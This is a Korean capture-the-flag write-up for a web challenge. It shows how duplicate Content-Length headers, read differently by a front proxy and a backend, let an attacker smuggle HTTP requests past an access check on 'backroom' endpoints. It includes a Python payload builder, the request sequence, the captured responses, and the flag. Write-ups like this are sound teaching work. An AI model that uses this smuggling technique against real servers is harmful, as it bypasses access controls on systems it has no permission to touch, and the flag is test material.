# Sherlock'd 2026 Quals - [Web Exploitation] The Adventure of the Three Desks

| 분야 | 점수(최종) | 풀이 |
|---|---|---|
| Web Exploitation | 50 | 2026-12-20 23:44 KST |

### Description

> Every statement passes three desks: the front desk, the transit clerk, and the archive. Each one counts the pages its own way. The front desk turns away anyone asking for the backroom, but it only reads the top sheet.

<br>

### Analysis

`GET /api/catalog`가 사실상 설명서였다. 공개 API는 `POST /api/intake`, `GET /api/echo` 등이고, backroom에는 `GET /backroom/records/open`(최신 영수증용 1회용 티켓)과 `GET /backroom/records/finalize`(`X-Case-Token`, `X-Receipt: <number>:<full SHA-256 hex>`)가 있다. 둘 다 `X-Desk-Origin: front`가 필요하다. 그 밖에 데스크 순서(front, transit, archive), 프레이밍 필드(Content-Length, Transfer-Encoding), 그리고 "A response surfaced by a later request may belong to an earlier operation."이라는 힌트가 있었다.

backroom을 그냥 부르면 403이다. intake 영수증은 sha256 앞 16hex만 보여 주지만 본문을 아니까 전체 해시는 직접 계산하면 된다.

`/api/echo`는 archive가 본 본문 바이트 수를 알려 줘서 프레이밍 차이를 재는 데 썼다. `CL: 5`, `CL: 3`에 본문 `abcde`를 보내면 `body_bytes: 3`이고 다음 요청은 404가 난다(남은 `de`가 앞에 붙음). 순서를 바꾸면 응답 없이 멈춘다. front는 첫 번째 CL, archive는 마지막 CL로 요청을 자른다.

<br>

### Solve

바깥 요청은 `GET /api/echo`에 CL을 `<내부 요청 길이>`, `0` 순으로 넣고 본문에 backroom 요청을 싣는다. front는 그걸 echo 본문으로 보고 넘기고, archive는 CL 0에서 끊은 뒤 남은 바이트를 별도 요청으로 처리한다.

```python
def smuggle(inner):
    return (f"GET /api/echo HTTP/1.1\r\nHost: {H}\r\nUser-Agent: z\r\n"
            f"Content-Length: {len(inner)}\r\nContent-Length: 0\r\n\r\n").encode() + inner
```

영수증은 연결 단위라 한 연결에서 순서대로 보냈다.

1. `POST /api/intake`로 본문 B 제출, 번호 받기
2. 숨긴 `open`(`X-Desk-Origin: front`), 다음 echo 응답에서 티켓 받기
3. 숨긴 `finalize`(`X-Case-Token: <ticket>`, `X-Receipt: <번호>:<sha256(B)>`)
4. echo를 몇 번 더 보내 밀린 응답 받기

숨긴 요청의 응답은 같은 연결의 다음 요청에서 나오고, 숨길 때마다 한 칸씩 더 밀린다.

```text
smuggle-open      {"origin":"front","body_bytes":0}
follow1           {"ticket":"<ticket>","receipt_number":1}
smuggle-finalize  {"origin":"front","body_bytes":0}
follow2           {"origin":"front","body_bytes":0}
follow3           {"closing_statement":"sherlockdgdg{thr33_d3sks_0n3_str34m_71c4}"}
```

#### 삽질

처음엔 CL과 TE 조합을 팠다. `Transfer-Encoding: chunked`를 섞으면 대부분 응답 없이 멈췄고 같은 연결의 후속 요청까지 막혔다. front는 CL만, transit은 chunked를 따르는 것 같았지만 CL 두 개가 더 단순하게 먹혀서 거기서 멈췄다.

<br>

### Flag

```
sherlockdgdg{thr33_d3sks_0n3_str34m_71c4}
```
